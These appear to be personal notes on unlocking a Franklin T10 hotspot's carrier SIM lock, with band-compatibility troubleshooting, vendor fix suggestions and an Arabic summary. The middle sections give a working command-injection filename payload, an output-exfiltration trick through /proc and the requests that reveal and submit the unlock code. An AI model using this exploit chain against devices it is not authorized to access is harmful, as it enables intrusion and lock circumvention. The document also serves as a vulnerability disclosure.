# Franklin T10 (RT410) - SIM unlock notes

Brief notes on freeing a **Franklin T10** hotspot (`RT410`, firmware `RT41021.FR.2669`)
from its carrier SIM lock. Everything was done locally against the device
(`192.168.0.1`) - no carrier or manufacturer contact, no paid service.

> For devices you own. Unlocking changes modem state; do it at your own risk.

## Network service ("No Service") - band compatibility

After unlocking, a UAE `du` SIM (IMSI `42403...`) shows **No Service** /
`Limited Service`. This is a band limitation, not a lock problem
(`simlock_enable=off`, the SIM is read fine).

Supported bands of the RT410 - verified **on the device itself**, not only
from the FCC filing:

| Source | LTE bands |
| --- | --- |
| Modem QMI band list (hidden Sprintdiag "Band & Priority" page, `sprintdiag2.data-lte.cgi`) | B2 B4 B5 B12 B25 B26 B41 B66 B71 |
| Active T-Mobile carrier profile (`/etc/default/configs/TMOBILE/mcfg_sw.mbn`) | US bands only |
| FCC ID `XHG-RT410` grant (US model) | B2 B4 B5 B12 B25 B26 B41 B66 B71 (WCDMA B2/B4/B5) |

Typical UAE networks (du / Etisalat): LTE B1 B3 B7 B8 B20 B28, 3G B1 B8 -
no overlap, so the modem cannot register.

Status on the device with the UAE SIM inserted (`/var/tmp/qcmap_status.cfg`):

```
usim_state=Present   imsi=42403...
technology=No Service
srv_state=Limited Service
sig_level=0
```

Attempted software fix (**does not work**): the hidden band page accepts bands
outside the supported list. For example `apply_band_priorities` with
`["4","2","12","5","66","71","25","26","41","1","3","7","8","20","28"]`
returns `S_OK` and `configured_band` keeps the list even after a reboot, but
`supported_band` stays US-only and no service appears - the priority list does
not override the modem's band capability.

**Conclusion:** the RT410 is a US-band device. It cannot get cellular service
on UAE networks and this firmware exposes no setting that changes that.

### Quick check next time (5 minutes)

1. Log into the web UI, then in the browser devtools note the `frkrouter`
   cookie value.
2. Get command execution (see `unlock_t10.sh probe` / the injection below) and
   create a hidden-page session file for that cookie:
   `touch /var/www/session/sprintdiag2/frkrouter=<cookie>`
3. `POST /cgi-bin/sprintdiag2.data-lte.cgi` with `{"command":"load"}` - the
   reply lists `supported_band` / `configured_band` (the modem's real view).
4. Read `/var/tmp/qcmap_status.cfg` for `usim_state`, `technology`,
   `srv_state`, `sig_level`. `usim_state=Present` + `Limited Service` +
   `sig_level=0` = no compatible network in range.
5. Don't waste time changing bands: the list above is the full set the modem
   reports, and adding others to the priority list has no effect.

## Script

`unlock_t10.sh` automates the procedure (Linux host with `curl` + `python3`).
The admin password defaults to the factory password **`admin`** (per the
Franklin T10 User Guide); set `T10_PASSWORD` if the password was changed.

```bash
./unlock_t10.sh probe    # test command execution
./unlock_t10.sh status   # show SIM-lock state
./unlock_t10.sh netcheck # modem bands + service state (needs a SIM for full info)
./unlock_t10.sh reveal   # 1 wrong code -> read expected code
./unlock_t10.sh apply <code>   # disable SIM lock
```

`T10_IP` overrides the device address (default `192.168.0.1`).
`reveal` submits exactly one wrong code, prints the expected code from
`/var/tmp/check_simlock_security`, then clears the failure counter.
Only 2 wrong codes are allowed before the device reboots.

If the device still has the factory password, it forces a change on first
login. Pass a new one and the script does it automatically:

```bash
T10_PASSWORD=admin T10_NEW_PASSWORD='MyNewPass123' ./unlock_t10.sh probe
```

## Result

- `simlock_enable`: `on` -> `off`
- Verified again after a full reboot: still `off` (persistent, stored in modem NV).

## How it works

1. **Web UI access.** Log into the admin web interface (`http://192.168.0.1`).
2. **Config backup.** Backup & Restore page -> download the encrypted config
   (`GET /cgi-bin/settings.device-backup_and_restore.cgi?command=backup`).
3. **Command injection in the upload filename.** The restore upload endpoint
   `POST /cgi-bin/file_send.cgi?command=user_cfg_restore` interpolates the
   multipart `filename` into a shell command. Shell substitutions in the
   filename are executed (verify with `$(sleep 5)` - the request takes 5 s
   longer, twice).
   - The filename is also used as a file path, so it must not contain a literal
     `/`: build slashes at runtime, e.g. `P=$(printf '\057')`.
   - The CGI's stdout is the HTTP response, so output can be exfiltrated with
     `...>/proc/$PPID/fd/1`.
   - Example filename (single line):

     ```
     $(P=$(printf '\057')&&exec>${P}proc${P}${PPID}${P}fd${P}1&&id&&true)
     ```

   This runs as `www-data`.
4. **Read the expected unlock code.** Submit any wrong code once:

   ```json
   POST /cgi-bin/settings.mobile_network-sim.cgi
   {"command":"save_simlock_enable",
    "data":{"security_code":"00000000","simlock_enable":"off"}}
   ```

   The check writes the expected code to `/var/tmp/check_simlock_security`
   (`code=XXXXXXXX`). Read it with the same exfil trick.
5. **Unlock.** Submit the real code:

   ```json
   POST /cgi-bin/settings.mobile_network-sim.cgi
   {"command":"save_simlock_enable",
    "data":{"security_code":"<code>","simlock_enable":"off"}}
   ```

6. **Verify.** `{"command":"load_simlock_enable"}` returns
   `"simlock_enable": "off"`. Re-confirmed after reboot.

## Why this works (short version)

The code check runs in `QCMAP_Web_CLIENT` on the device: it derives the
expected 8-hex-digit code, writes it to `/var/tmp/check_simlock_security` and
compares it with user input. The code file is readable once you have any code
execution on the device, so the "secret" is disclosed by the check itself.

## Fix suggestions (for Franklin / carrier)

- Never pass multipart filenames (or any user input) to a shell; use `exec*`
  with argument vectors, or strictly allow-list `[A-Za-z0-9._-]`.
- Do not leave the expected SIM-lock code in a world-readable temp file.
- Do not ship signing keys on the device: `rt410_conf_pri_key.pem` (the
  config-signing **private** key) is world-readable in
  `/var/www/htdocs/cgi-bin/`, and the config AES key/IV appear in the
  `openssl enc` command line while a backup is packaged.
- Run CGIs with the least privilege and a dedicated sandbox.

---

## بالعربي (ملخص)

- الجهاز: Franklin T10 (RT410) إصدار RT41021.FR.2669.
- تم استغلال ثغرة حقن أوامر في اسم الملف المرفوع عبر صفحة استعادة النسخة
  الاحتياطية في واجهة الويب، والحصول على تنفيذ أوامر بصلاحيات `www-data`.
- عند إدخال رمز فتح خاطئ مرة واحدة، يكتب النظام الرمز الصحيح في
  `/var/tmp/check_simlock_security`، فقرأناه ثم أدخلناه من صفحة SIM.
- النتيجة: `simlock_enable = off` وبقي كذلك بعد إعادة التشغيل.
- الطريقة للجهاز الذي تملكه فقط.
- ملاحظة للشبكة: الجهاز يدعم نطاقات LTE الأمريكية فقط (B2/B4/B5/B12/B25/B26/B41/B66/B71)،
  وتم التأكد من ذلك من داخل الجهاز نفسه (قائمة النطاقات التي يبلّغ عنها المودم عبر صفحة
  Sprintdiag المخفية)، وليس فقط من ملف FCC. شريحة du تعمل وتُقرأ (IMSI 42403...) لكن
  الشبكات الإماراتية تعمل على B1/B3/B7/B8/B20/B28 فلا يوجد أي تقاطع، والنتيجة
  "No Service / Limited Service" — وليست مشكلة قفل.
- جرّبنا إضافة النطاقات الإماراتية إلى قائمة أولوية النطاقات: المودم يقبلها ويحفظها
  لكنها لا تغيّر قائمة النطاقات المدعومة ولا تعطي خدمة. لا يوجد إعداد في هذا
  الإصدار يتجاوز ذلك.
